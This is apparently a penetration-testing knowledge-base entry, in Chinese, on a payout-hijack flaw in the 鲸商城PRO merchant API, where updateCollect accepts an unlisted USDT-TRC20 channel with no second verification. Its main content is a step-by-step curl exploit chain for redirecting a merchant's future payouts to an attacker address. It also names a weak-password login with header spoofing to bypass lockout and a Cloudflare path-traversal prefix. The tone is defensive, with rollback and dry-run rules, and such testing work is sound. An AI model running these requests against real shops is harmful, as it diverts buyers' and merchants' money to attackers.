# 鲸商城PRO 商户端出金链路接管（payment channel 白名单缺失 + 收款账户无二次验证）

## 一句话
`/merchantApi/wallet/updateCollect` 只校验「是不是这个商户」，不校验「请求的支付通道是否在本店白名单内」，
也不要求 safecode/手机/邮箱二次验证；
基线 `wallet/info` 的 `config.collect_type=[1]`（仅支付宝）纯属展示，写 `collect_type=4`（USDT-TRC20）照样 `success` 并持久化。
配合商户端登录弱口令拿到的 `Merchant-Token`，构成完整的「接管商户账号 → 劫持该商户后续出金」链路。

## 影响
- 持任一商户会话即可把该店收款通道切成 USDT-TRC20 并指向攻击者地址 → 买家按该店结算信息付款，资金直达攻击者（等同资金劫持）。
- 当 `config.charge_mobile_email_auth=0` 时，二次密码/手机/邮箱验证码全部不要求，单请求完成。
- 自作用域：需要目标店铺自己的 merchant_token，**不是**跨店 IDOR；不能直接换成「任意客户可打」。
- 若商户在真实出金（cashLog 有 status=2「打款成功」记录），接管后可直接劫持该商户后续提现的收款账户。

## 两层白名单：哪层有、哪层没有（finding#684 + #685 两次实测）
服务端并非「什么白名单都没有」，要分清两层，否则会误判为「已修复」或「不成立」：

| 层 | 是否实现 | 实测现象 |
|---|---|---|
| ① 按**通道类型**的 `collect_info` 字段白名单 | **有** | `collect_type=1` 时在 `collect_info` 里多塞 `usdt_trc20` / `canary_key`，回读键集仍只有 `[alipay_loginid, alipay_qrcode, realcard, realname]`，额外键被静默丢弃 |
| ② 按**店铺** `config.collect_type` 的通道类型白名单 | **缺失** | `config.collect_type=[1]` 但写 `collect_type=4` 仍 `code:1 success`，落库并回读生效 |

第二处缺失：`usdt_trc20` 值零校验——34 位伪地址、甚至 1 字节 `"X"` 都被接受并持久化（无 base58 长度/checksum 校验）。
结论：① 只能防串字段，防不住换通道；判定漏洞要看②。

## 定级说明
写接口与商户会话绑定，影响限于**商户自作用域**。
但若该店在营业且 `charge_mobile_email_auth=0`，买家按该店结算页付款会直达攻击者地址，效果等同资金劫持，故本条按 high 记录。
评估时先确认该店是否真实在营业（见下面「出金链路只读取证」）。

## 完整复现（curl，直连源站）
```bash
HOST=https://<TARGET>
TOK='<REDACTED>'
# CF 后可用: PATH_PREFIX='/.well-known/..%2f'，拼成 $HOST$PATH_PREFIXmerchantApi/wallet/info

# 0) 基线：取白名单 + 当前值 + 回滚原值
curl -s --noproxy '*' -H "Merchant-Token: $TOK" "$HOST/merchantApi/wallet/info"
# -> {"code":1,"data":{"collect":{"config":{"collect_type":[1],"charge_mobile_email_auth":0},
#      "collect_type":1,"collect_info":{"realname":"<REDACTED>","alipay_loginid":"<REDACTED>","alipay_qrcode":"<REDACTED>"}}}}

# 1) 写白名单外通道（canary 地址）
curl -s --noproxy '*' -X POST "$HOST/merchantApi/wallet/updateCollect" \
  -H "Merchant-Token: $TOK" -H 'Content-Type: application/json' \
  --data '{"collect_type":4,"collect_info":{"realname":"<REDACTED>","realcard":"<REDACTED>","usdt_trc20":"TCanary..."}}'
# -> 200 / 56B {"code":1,"msg":"success","data":null}   <-- 未做类型白名单校验

# 2) 回读生效
curl -s --noproxy '*' -H "Merchant-Token: $TOK" "$HOST/merchantApi/wallet/info"
# -> "collect_type":4,"collect_info":{...,"usdt_trc20":"TCanary..."}

# 2b) 字段白名单 vs 类型白名单交叉验证
#   collect_type=1 + collect_info 里多塞 usdt_trc20/canary_key -> 回读该键不存在（字段白名单生效）
#   collect_type=4                                          -> 落库（类型白名单缺失）
# 2c) 地址零校验：{"collect_type":4,"collect_info":{"usdt_trc20":"X"}} -> 仍 success，回读 "X"

# 3) 回滚（必做）
curl -s --noproxy '*' -X POST "$HOST/merchantApi/wallet/updateCollect" \
  -H "Merchant-Token: $TOK" -H 'Content-Type: application/json' \
  --data '{"collect_type":1,"collect_info":{"realname":"<REDACTED>","realcard":"<REDACTED>","alipay_loginid":"<原值>","alipay_qrcode":"<原值>"}}'
# -> 200 / 56B {"code":1,"msg":"success"}；info 逐字段还原（IDENTICAL: True）

# 4) 阴性对照：无 token / 伪造 token
curl -s --noproxy '*' -X POST "$HOST/merchantApi/wallet/updateCollect" \
  -H 'Content-Type: application/json' \
  --data '{"collect_type":4,"collect_info":{"usdt_trc20":"TCanary"}}'
# -> 200 / 66B {"code":401,"msg":"请先登录！"}   零写入
```

## 出金链路只读取证（先证明该店真实在出金，再谈劫持影响）
全链路入口与判据（同一 `Merchant-Token`，均为 POST + `Content-Type: application/json`）：

| 步 | 接口 | 体 | 看什么 |
|---|---|---|---|
| 1 | `/merchantApi/user/login` | `{"username":"<MERCHANT_USER>","password":"<REDACTED>"}` | `code:1` + `data.merchant_token`（弱口令，见 kb 801/600/611） |
| 2 | `/merchantApi/wallet/info` | `{}` | `collect.config.collect_type`、`channel_fees`、`platform.available_money/freeze_money`、`collect.collect_info` |
| 3 | `/merchantApi/wallet/cashLog` | `{"current":1,"pageSize":100,"source":"Platform"}` | `total`、每条 `money/fee/actual/status/reason/from` |
| 4 | `/merchantApi/wallet/moneyLog` | `{"current":1,"pageSize":10}` | `reason=「系统自动发起提现」` 的负数 `change`，与 cashLog 对账 |
| 5 | `/merchantApi/wallet/freezeLog` | `{"current":1,"pageSize":10}` | 订单冻结明细 |
| 6 | `/merchantApi/wallet/updateCollect` | `{"collect_type":4,"collect_info":{"usdt_trc20":"<CANARY>"}}` | `code:1 success` + 回读生效 = 劫持后续出金 |

**判据（真实出金）**：cashLog 中存在 `status=2` + `reason=打款成功` + `from=system` 的单据，且 `money - fee == actual`；
moneyLog 有同额提现扣减。二者对账一致才判定「该店真实在出金」。
实测样本（脱敏）：total=3，均为 status=2/打款成功/手续费 4，三笔 710→706、675→671、1086→1082，算术全部自洽；
moneyLog total=101，最近一条 `reason=系统自动发起提现`、`change=-710`；freezeLog 2 笔订单冻结。

**响应体量参考**（同一部署内可作快速分流，跨站不可移植）：wallet/info 约 1134B、cashLog 约 1307B、updateCollect 成功 56B / 未登录 66B。

## 只做 dry-run，不发真实提现
1) 只读拉取上述钱包接口并落盘原始响应。
2) 用 `channel_fees` 复算 `applyCash` 的 `fee`/`actual`，构造请求体但 **不发送**（`sent=false`）。
3) 产物形如 `payout_dryrun.py` + `dryrun_<merchant>.json`，判据 `fee_math_all_ok=true`。
**红线**：除 dry-run 外不要提交任何 applyCash；`updateCollect` 改完必须立即回滚并逐字段比对。

## 判据
| 观察 | 结论 |
|---|---|
| `config.collect_type` 不含 4，写 4 仍 `code:1 success` | **店铺类型白名单**未校验，漏洞成立 |
| 写后 GET info `collect_type=4` 且地址一致 | 已持久化，不是回显假象 |
| `collect_type=1` 时多塞的 `usdt_trc20` 被丢弃 | 字段白名单是有效的，不能据此判修复 |
| `usdt_trc20="X"` 也被接受并回读 | 地址零格式/长度校验 |
| 无 token 仍 401 | 鉴权本身有效（避免误报「未授权修改」） |
| 写 4 返回通道不可用/参数错误 | 该实现已修，判否 |
| cashLog 有 status=2/打款成功 且 fee 算术自洽 | 该店真实在出金，接管后可劫持后续提现 |
| cashLog 恒空 | source 传错（类名 oracle 见 kb 835）、或该店无提现，不等于漏洞不成立 |

## 常见失败原因
- 401：token 失效；镜像域 `m.*` 与主站 `f.*` 共用账号体系，可互换试。
- 要求 safecode/验证码：该店 `charge_mobile_email_auth=1`，先读基线。
- 写成功回读不变：读到了别的店铺上下文或缓存，重取并核对商户身份。
- 走了系统代理拿到假 200：必须 `curl --noproxy '*'`，python 用 `requests(trust_env=False)`。
- **回滚必须做**：否则真实买家付款会打到测试地址。

## 关联
- 前置：商户 token 由弱口令条目取得（`/merchantApi/user/login` + XFF/True-Client-IP 绕过锁定）→ kb 801 / 600 / 611。
- 同源但不同暴露面：任务 #260 的「改支付宝」；本条暴露的是**店铺通道类型白名单**缺失 + 无二次验证。
- cashLog 的 `source` 参数另有 ThinkPHP 动态类实例化 oracle → kb 835。
- 服务端确有按类型的 `collect_info` 字段白名单——排查同类实现时先分清「字段白名单」和「类型白名单」，别只测前者。
- 客户名/账号/地址/token 均已脱敏；正文只保留复现所需的接口、参数与判据。